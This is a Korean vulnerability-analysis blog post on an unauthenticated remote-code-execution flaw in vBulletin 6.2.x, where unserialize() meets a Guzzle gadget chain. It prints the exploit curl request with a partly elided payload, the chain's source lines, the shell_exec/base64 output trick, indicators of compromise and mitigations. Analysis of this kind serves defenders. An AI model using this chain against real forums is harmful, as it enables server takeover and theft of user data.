---
title: "[취약점 분석] 게스트의 POST 한 번 — vBulletin2Shell, unserialize에서 shell_exec까지"
seo_title: "vBulletin2Shell — 게스트 POST 한 번으로 끝나는 RCE"
slug: vbulletin2shell-contententry-editor-rce
date: "2026-12-07"
time: "09:40"
category: "취약점 분석"
tags: ["vBulletin", "CVE-2026-137330", "CVE-2026-137328", "CWE-502", "PHP 객체 주입", "Guzzle", "역직렬화", "웹 포럼"]
thumbnail: /assets/images/thumb_vbulletin2shell.png
summary: "vBulletin 6.x 자기 호스팅 포럼에서 로그인하지 않은 방문자가 POST 한 번을 보내면 웹 서버 권한으로 명령이 실행됐다. 원인은 BBCode 첨부 설정이 unserialize()로 그대로 들어가던 자리이고, 그 안에 묶여 있던 Guzzle 7.x가 FileCookieJar::__destruct → PumpStream::__toString → HandlerStack::resolve 사다리를 제공했다. 명령 출력은 'Undefined constant' 오류 문자열에 base64로 실려 같은 응답으로 돌아온다. 11월 19일 패치 노트는 검색·쪽지 API 정보 노출이라고만 적었고, 코드 실행이 고쳐졌다는 말은 없었다. 공개 PoC의 요청 원문과 Guzzle 소스, 패치가 세운 벽, 지금 로그에서 볼 것을 정리한다."
author: "김도현"
---

11월 19일, vBulletin은 자기 호스팅 6.2.2·6.2.3·6.2.4용 보안 패치를 냈다. 공지문은 짧았다. "검색 API와 쪽지 API에서 불필요한 사용자 정보가 노출될 수 있는 보안 문제가 발견되어 수정했다." 패치 파일을 내려받아 덮어쓰라는 안내와, 패치 뒤 'Suspect Files Diagnostic'에 변경 파일이 잘못 잡힐 수 있다는 주의가 전부였다. 원격 코드 실행이라는 단어는 없었다.

12월 1일, 보안 연구자 Duarte Santos가 그 패치가 실제로 닫은 것의 분석을 공개했다. `vBulletin2Shell`이라 이름 붙인 `CVE-2026-137330`은 **로그인하지 않은 방문자의 POST 요청 한 번**으로 웹 서버 사용자 권한의 명령 실행까지 간다. 계정도, 세션도, 사용자 클릭도 필요 없다. 요청 하나에 셸 명령 하나이고, 결과는 같은 응답 본문에 실려 돌아온다.

영향 범위는 vBulletin 6.2.2 패치 레벨 1 미만, 6.2.3 패치 레벨 1 미만, 6.2.4 패치 레벨 1 미만 전부다. vBulletin은 자사 기준 4만 개가 넘는 온라인 커뮤니티가 쓰는 소프트웨어다. 포럼 데이터베이스에는 쪽지 원문, 가입 이메일, 비밀번호 해시가 들어 있고, 이 취약점은 웹 서버 계정으로 설정 파일을 읽어 그 데이터베이스에 닿는 경로까지 열어 준다.

| 항목 | 상태 |
| :--- | :--- |
| 영향 제품 | **확인** — 자기 호스팅 vBulletin 6.2.2·6.2.3·6.2.4 (각 패치 레벨 1 미만). vBulletin Cloud는 자동 패치 |
| 취약 유형 | **확인** — PHP 객체 주입(CWE-502). BBCode 첨부 설정이 `unserialize()`로 전달 |
| 심각도 | **확인** — VulnCheck CVSS 3.1 9.8, CVSS 4.0 9.3. CISA SSVC `exploitation: poc`, `automatable: yes`, `technicalImpact: total` |
| 공개 PoC | **확인** — 요청 원문·직렬화 페이로드·응답 해석 전부 공개 (12월 1일) |
| 실제 악용 | **미확인** — 12월 7일까지 공격 관측 보도 없음. PoC 공개만 확인된 상태 |
| CISA KEV | **미등재** — 12월 4일 자 카탈로그 1,814건에 없음. vBulletin 항목은 2019·2020년 CVE 2건뿐. VulnCheck KEV에는 등재 |
| NVD 분석 | **없음** — NVD 레코드 상태가 `Deferred`. 점수는 VulnCheck 것이 그대로 표시됨 |
| 패치 | **확인** — 6.2.2 PL1·6.2.3 PL1·6.2.4 PL1 (2026-11-19). 이전 버전은 6.2.4 PL1로 업그레이드 |

NVD가 이 CVE를 직접 분석하지 않고 `Deferred`로 두었다는 점은 실무에서 의미가 있다. 취약점 관리 도구가 NVD 상태를 근거로 우선순위를 정한다면, 이 항목은 "분석 대기"로 남아 있을 수 있다. 반대로 VulnCheck는 자사 KEV에 넣었고, CISA 조정관 명의의 SSVC 평가는 악용 단계를 `poc`로, 자동화 가능을 `yes`로 적었다. 요청 하나짜리 익스플로잇이 공개돼 있다는 사실이 그대로 점수에 반영된 셈이다.

## 1. 요청 하나가 지나가는 네 개의 문

공격면은 관리자 페이지도, 로그인 폼도 아니다. 게스트가 템플릿을 렌더링하는 정상 기능이다. 연구자가 정리한 호출 사슬은 이렇다.

```text
#1  POST /ajax/render/contententry_editor        세션 없는 게스트
#2  bbcode::parseWysiwyg()                       conversation[rawtext] + conversation[attachments]
#3  unserialize($settings)                       includes/vb5/template/bbcode.php — 클래스 제한 없음
#4  FileCookieJar::__destruct() → PumpStream::__toString() → HandlerStack::resolve()
#5  shell_exec("id")                             웹 서버 사용자 권한
```

1번 문이 열려 있는 이유는 기능 설계 그 자체다. `contententry_editor`는 글쓰기 화면의 에디터를 서버에서 렌더링해 주는 엔드포인트이고, 게스트도 이 화면을 받을 수 있다. POST 필드는 템플릿 변수로 그대로 들어간다. 문제는 그다음, 2번 문이다. 템플릿이 `conversation[rawtext]`와 `conversation[attachments]`를 BBCode 파서에 넘기고, `[ATTACH=CONFIG]n1[/ATTACH]`라는 태그를 만나면 파서가 1번 첨부의 설정을 읽는다.

3번 문에서 그 설정이 `unserialize()`로 들어간다. 위치는 `includes/vb5/template/bbcode.php`, 클래스 제한은 없다. PHP의 `unserialize()`는 기본값이 "모든 클래스 허용"이므로, 직렬화 문자열 안에 적힌 클래스 이름이 오토로드 경로에 있으면 그 클래스의 객체가 그대로 만들어진다. 사용자가 보낸 문자열로 객체를 만드는 순간, 그 객체의 소멸자·매직 메서드가 공격자의 코드가 된다. 이것이 CWE-502의 전형이다.

요청 원문은 이렇게 생겼다. 마지막 `settings` 필드가 페이로드다.

```bash
curl -s https://forum.example.com/ajax/render/contententry_editor \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'editPost=1' \
  --data-urlencode 'conversation[rawtext]=[ATTACH=CONFIG]n1[/ATTACH]' \
  --data 'conversation[attachments][0][nodeid]=1' \
  --data-urlencode 'conversation[attachments][0][settings]=a:2:{i:0;O:32:"vB_Mail_Transport_PhpMailer_Smtp":0:{}i:1;O:31:"GuzzleHttp\Cookie\FileCookieJar":4:{...}}'
```

## 2. 클래스 제한이 없다는 것의 무게

`unserialize()`의 위험은 "직렬화를 썼다"가 아니라 "무엇이든 만들 수 있게 뒀다"에 있다. PHP는 `allowed_classes` 옵션으로 만들 수 있는 클래스를 제한할 수 있는데, 이 호출에는 그 제한이 없었다. 그래서 남은 문제는 하나다. 이 코드베이스 안에 **공격자가 원하는 순서로 호출되는 체인**이 있는가.

vBulletin 6에는 있었다. 다만 vBulletin 자체 클래스가 아니라, 함께 번들된 Guzzle이 제공했다. 연구자가 쓴 페이로드는 배열 두 칸짜리다.

| 칸 | 객체 | 역할 |
| :--- | :--- | :--- |
| 0 | `vB_Mail_Transport_PhpMailer_Smtp` (빈 객체) | vBulletin 오토로더가 Guzzle을 로드하게 만드는 방아쇠 |
| 1 | `GuzzleHttp\Cookie\FileCookieJar` | 소멸자에서 시작하는 실제 체인 |
| 1-1 | `GuzzleHttp\Psr7\PumpStream` (`filename` 자리에 들어감) | 문자열 변환 시 콜백 호출 |
| 1-1-1 | `GuzzleHttp\HandlerStack` (`source` 배열의 0번) | 함수 이름 배열을 실제 호출로 바꾸는 지점 |

0번 객체는 스스로 아무것도 하지 않는다. 이 클래스의 정의를 로드하는 과정에서 Guzzle 클래스들이 오토로드되고, 그 덕에 1번 객체의 클래스들이 존재하게 된다. 직렬화 페이로드가 "쓰이지 않는 객체"를 먼저 넣는 이유가 여기 있다. 오토로드는 객체를 만드는 시점에 일어나므로, 순서를 맞추지 않으면 체인의 클래스가 정의되지 않은 채로 실패한다.

## 3. Guzzle이 제공한 사다리

체인의 세 클래스는 모두 Guzzle 7.x 소스에 있다. 12월 7일 현재 공개된 `guzzle/guzzle` 7.9와 `guzzle/psr7` 2.x 코드를 대조하면 사슬이 그대로 읽힌다.

먼저 소멸자다. `FileCookieJar`는 소멸 시 자기 `filename` 프로퍼티를 인자로 저장을 시도한다.

```php
// guzzle/guzzle src/Cookie/FileCookieJar.php:45
public function __destruct()
{
    $this->save($this->filename);
}

// 같은 파일 :68 — filename이 문자열로 변환된다
if (false === \file_put_contents($filename, $jsonStr, \LOCK_EX)) {
```

평소 `filename`은 문자열 경로다. 공격자는 여기에 `PumpStream` 객체를 넣었다. PHP는 `file_put_contents()`의 첫 인자를 문자열로 요구하므로, 객체에 `PHP_EOL`이 아니라 `__toString()`이 있으면 그것을 호출해 문자열로 바꾼다. 그 순간 공격자가 고른 객체의 메서드가 실행된다.

```php
// guzzle/psr7 src/PumpStream.php:54
public function __toString(): string
{
    try {
        return Utils::copyToString($this);
    } catch (\Throwable $e) { ... }

// 같은 파일 :126, :164 — read()가 pump()를 부르고, pump가 source를 호출한다
public function read($length): string { ... $this->pump($remaining); ... }

private function pump(int $length): void
{
    if ($this->source !== null) {
        do {
            $data = ($this->source)($length);
```

`source`는 호출 가능한 값이면 무엇이든 된다. 페이로드는 여기에 `[HandlerStack 객체, "resolve"]` 배열을 넣었다. PHP에서 `[$객체, "메서드명"]` 배열은 유효한 콜러블이므로, `($this->source)($length)`는 `HandlerStack::resolve()`를 호출한다.

마지막 계단이 함수 호출 사슬을 만든다.

```php
// guzzle/guzzle src/HandlerStack.php:202
public function resolve(): callable
{
    if ($this->cached === null) {
        if (($prev = $this->handler) === null) {
            throw new \LogicException('No handler has been specified');
        }

        foreach (\array_reverse($this->stack) as $fn) {
            $prev = $fn[0]($prev);
        }
        $this->cached = $prev;
```

`handler`는 `"id"`, `stack`은 `[["constant"], ["base64_encode"], ["shell_exec"]]`다. `array_reverse()`가 순서를 뒤집으므로 실제 호출은 이렇게 된다.

```text
shell_exec("id")                 → "uid=33(www-data) gid=33(www-data) ..."
base64_encode(위 출력)            → "dWlkPTMzKHd3dy1kYXRhKSA..."
constant("dWlkPTMzKHd3dy1kYXRhKSA...")
```

마지막 `constant()`가 던지는 것은 "그런 상수가 없다"는 오류다. 그런데 PHP의 `Undefined constant` 오류 메시지는 **찾으려던 이름을 그대로 담는다**. 그래서 명령 출력이 base64로 인코딩된 채 오류 문자열에 실린다. vBulletin은 이 오류를 JSON 오류 응답으로 직렬화해 돌려주고, 공격자는 base64를 풀어 결과를 읽는다.

```json
{"errors":[["unexpected_error","Undefined constant \"dWlkPTMzKHd3dy1kYXRhKSBnaWQ9MzMod3d3LWRhdGEpIGdyb3Vwcz0zMyh3d3ctZGF0YSkK\""]]}
```

```bash
$ echo dWlkPTMzKHd3dy1kYXRhKSBnaWQ9MzMod3d3LWRhdGEpIGdyb3Vwcz0zMyh3d3ctZGF0YSkK | base64 -d
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

셸 출력을 base64로 감싼 이유는 기술적이다. 명령 출력에는 공백과 개행이 섞여 있어 그대로는 상수 이름이 될 수 없다. base64는 출력을 영숫자와 `+`, `/`, `=`로만 바꾸므로, 오류 메시지라는 좁은 통로에 안전하게 실어 보낼 수 있다. 결과적으로 이 취약점은 전형적인 블라인드 RCE가 아니라, 요청 하나에 응답 하나가 오가는 상태 없는 셸이다. 연구자의 PoC도 명령마다 요청을 새로 보내는 방식이다.

체인의 성격을 한 줄로 줄이면 이렇다. **패치되지 않은 것은 vBulletin의 `unserialize()` 호출이고, 실제 총을 쏜 것은 번들된 Guzzle이었다.** 이 구분이 6절의 패치 분석에서 다시 중요해진다.

## 4. 침해 지표

공격이 성립하면 서버에는 특별한 흔적이 남지 않는다. 파일을 쓰지 않고, 프로세스를 메모리에 남기지 않고, 명령마다 요청이 하나씩 온다. 남는 것은 웹 서버 접근 로그와, 오류 응답 본문이다.

| 지표 | 유형 | 값 |
| :--- | :--- | :--- |
| `POST /ajax/render/contententry_editor` | 경로 | 세션 쿠키 없는 요청. 정상 편집기 렌더링과 같은 경로라 사용자 에이전트·빈도로 갈라야 함 |
| `routestring=ajax/render/contententry_editor` | 우회 경로 | 같은 라우트를 쿼리·본문 파라미터로 지정하는 형태 |
| `[ATTACH=CONFIG]n1[/ATTACH]` + `settings=` | 본문 | `conversation[rawtext]`에 첨부 설정 참조, `conversation[attachments][0][settings]`에 직렬화 문자열 |
| `vB_Mail_Transport_PhpMailer_Smtp` | 페이로드 | 직렬화 문자열 안의 오토로드 방아쇠 클래스 |
| `GuzzleHttp\Cookie\FileCookieJar` · `Psr7\PumpStream` · `HandlerStack` | 페이로드 | 체인을 구성하는 클래스 이름. 정상 요청에는 직렬화 형태로 나타나지 않음 |
| `"Undefined constant \"` + base64 | 응답 | 명령 실행 성공 시 JSON 오류 응답에 실리는 형태 |

로그에서 가장 먼저 볼 것은 경로다. 게스트가 이 엔드포인트로 POST를 보내는 정상 시나리오는 거의 없다. 다만 정상 사용자도 글쓰기 화면을 열면 이 라우트를 지나가므로, 경로만으로는 부족하다. 요청 본문 로깅이 켜져 있다면 `settings` 파라미터의 직렬화 문자열이 결정적이다. 꺼져 있다면 응답 코드와 크기 분포로 좁히는 수밖에 없다. 명령 실행이 성공한 응답은 200이면서 본문에 `errors` 배열이 들어 있고, 실패한 정상 렌더링과 달리 본문 크기가 명령 출력만큼 들쭉날쭉하다.

응답 본문을 로그로 남기지 않는 구성이라면 프록시 단에서 `Undefined constant` 문자열을 잡는 규칙을 임시로 걸어 둘 만하다. 이 취약점의 출력 통로가 그 문자열이기 때문이다.

## 5. 패치가 세운 벽

패치의 핵심은 연구자 설명대로 `unserialize()`가 객체를 거부하게 만든 것이다. `allowed_classes`를 비우면 직렬화 문자열 안의 `O:` 항목은 객체가 아니라 `__PHP_Incomplete_Class`로 남고, 소멸자도 매직 메서드도 호출되지 않는다. 체인의 1번 계단이 통째로 사라진다.

이 선택이 중요한 이유는 Guzzle을 고치지 않았다는 점이다. Guzzle의 `FileCookieJar`, `PumpStream`, `HandlerStack` 조합은 Guzzle의 버그가 아니다. PHP 생태계 어디에나 있는 평범한 클래스들이고, 직렬화된 입력을 받는 애플리케이션이 있으면 언제든 사다리가 된다. vendored 라이브러리를 패치하는 대신 입력 지점에서 객체 생성을 막은 것은, 같은 클래스가 다른 경로로 다시 악용되는 것을 함께 막는 방식이다.

벽의 위치가 입력 지점이라서 생기는 부작용도 있다. `unserialize()`로 객체를 정당하게 주고받던 기능이 있다면 그 기능은 함께 멈춘다. vBulletin이 6.2 계열 세 브랜치에 각각 패치 레벨을 붙여 배포한 이유가 여기에 있을 것이다. 브랜치마다 코드가 달라 같은 한 줄을 넣을 수 없었고, 그래서 패치 파일도 버전별로 나뉘었다.

운영자 입장에서 주의할 점이 두 가지 있다.

첫째, **버전 표시로는 패치 여부를 알 수 없다.** vBulletin은 홈페이지 소스에 `<meta name="generator" content="vBulletin 6.2.1" />` 형태로 버전을 노출하는데, 이 값에는 패치 레벨이 없다. 관리자는 `members.vbulletin.com/patches.php`에서 받은 파일이 실제로 서버에 반영됐는지를 파일 시각이나 체크섬으로 따로 확인해야 한다. 공지문에 "패치가 Suspect Files Diagnostic에 변경 파일로 잘못 잡힐 수 있다"고 적힌 것도 이 맥락이다. 진단 화면에 뜨는 변경 파일 경고를 무시하라고 안내한 것이지, 패치가 적용되지 않았다는 뜻이 아니다. 반대로 경고가 하나도 없다면 패치 파일이 안 올라갔을 가능성을 먼저 의심해야 한다.

둘째, **같은 패치가 세 건을 함께 닫았다.** 이번 패치에는 코드 실행 외에 두 건이 더 들어 있다.

| CVE | 내용 | CVSS 3.1 |
| :--- | :--- | :--- |
| `CVE-2026-137330` | BBCode 첨부 설정 객체 주입 → 무인증 RCE (vBulletin2Shell) | 9.8 |
| `CVE-2026-137328` | 접근 제어 결함으로 비로그인 사용자가 전체 쪽지 열람 | 7.5 |
| `CVE-2026-137329` | 검색 결과 IDOR로 타인의 검색 결과·연결된 쪽지 열람 | 6.5 |

연구자는 이 과정에서 6건을 더 찾아 비공개로 제보했고, 그중 4건은 수정 전까지 내용이 공개되지 않는다. 즉 지금 6.2.4 PL1로 올린 사이트도 이 연구 계열의 나머지 결과에 대해서는 아직 답이 나오지 않은 상태다.

## 6. 지금 운영 중인 포럼에서 할 일

**먼저 버전을 확정한다.** 홈페이지 `generator` 메타 태그로 6.2.x 여부를 보고, 패치 레벨은 파일 반영 여부로 확인한다. 6.2.4 PL1, 6.2.3 PL1, 6.2.2 PL1 중 하나가 아니면 취약하다. 6.2.1 이하는 6.2.4 PL1로 올려야 한다. vBulletin Cloud 고객은 조치할 것이 없다.

**패치가 즉시 어렵다면 경로를 좁힌다.** 연구자가 제시한 임시 완화는 WAF에서 해당 라우트로 가는 POST를 막는 것이다. 중요한 것은 두 형태를 모두 막아야 한다는 점이다. 경로 자체(`/ajax/render/contententry_editor`)와, 같은 라우트를 파라미터로 넘기는 `routestring=ajax/render/contententry_editor`가 쿼리스트링과 본문 양쪽에 올 수 있다. 한쪽만 막으면 다른 쪽으로 그대로 통과한다. 이 완화는 vBulletin이 공식적으로 검증한 것이 아니라 연구자 제안이고, 정상 편집기 기능에 영향을 줄 수 있다.

**이미 뚫렸을 가능성을 따로 본다.** 이 취약점은 파일을 남기지 않으므로, 흔적은 로그와 자격증명 쪽에 있다. 실행 주체가 웹 서버 사용자라는 것은 그 계정이 읽을 수 있는 것 전부 — 포럼 설정 파일과 그 안의 데이터베이스 접속 정보 — 가 노출 범위라는 뜻이다. 설정 파일이 읽혔다고 판단되면 데이터베이스 계정과 관리자 계정 자격증명을 회전하고, 쪽지·이메일·비밀번호 해시가 포함된 사용자 테이블을 노출로 가정해야 한다. `CVE-2026-137328`이 보여 주듯 이번 결함 묶음은 쪽지 열람까지 포함하므로, "코드 실행 흔적이 없다"와 "데이터가 안 나갔다"는 다른 문제다.

**로그 보존 기간을 확인한다.** 이 사건의 공개 PoC가 12월 1일에 나왔고, 패치는 11월 19일에 나왔다. 패치를 미룬 사이트는 11월 19일 이후에도 취약한 상태로 인터넷에 떠 있었고, 12월 1일부터는 누구나 요청 원문을 복사해 쓸 수 있는 상태다. 접근 로그가 30일 보존이라면 그 구간이 이미 잘려 나가고 있을 수 있다. 지금이라면 아직 남아 있는 로그부터 확보하는 것이 먼저다.

이 사건에서 남는 교훈은 패치 노트의 문장이다. "검색과 쪽지 API에서 불필요한 정보가 노출될 수 있다"는 문장은 틀린 말이 아니지만, 같은 패치가 무인증 코드 실행을 닫았다는 사실은 담고 있지 않았다. 패치 노트를 읽고 위험도를 판단하는 조직이라면, 노트의 표현이 아니라 패치 파일이 바꾼 파일 목록을 봐야 한다. 이번에는 그 파일 중 하나가 BBCode 파서였고, 그 안의 한 줄이 `unserialize()`였다.
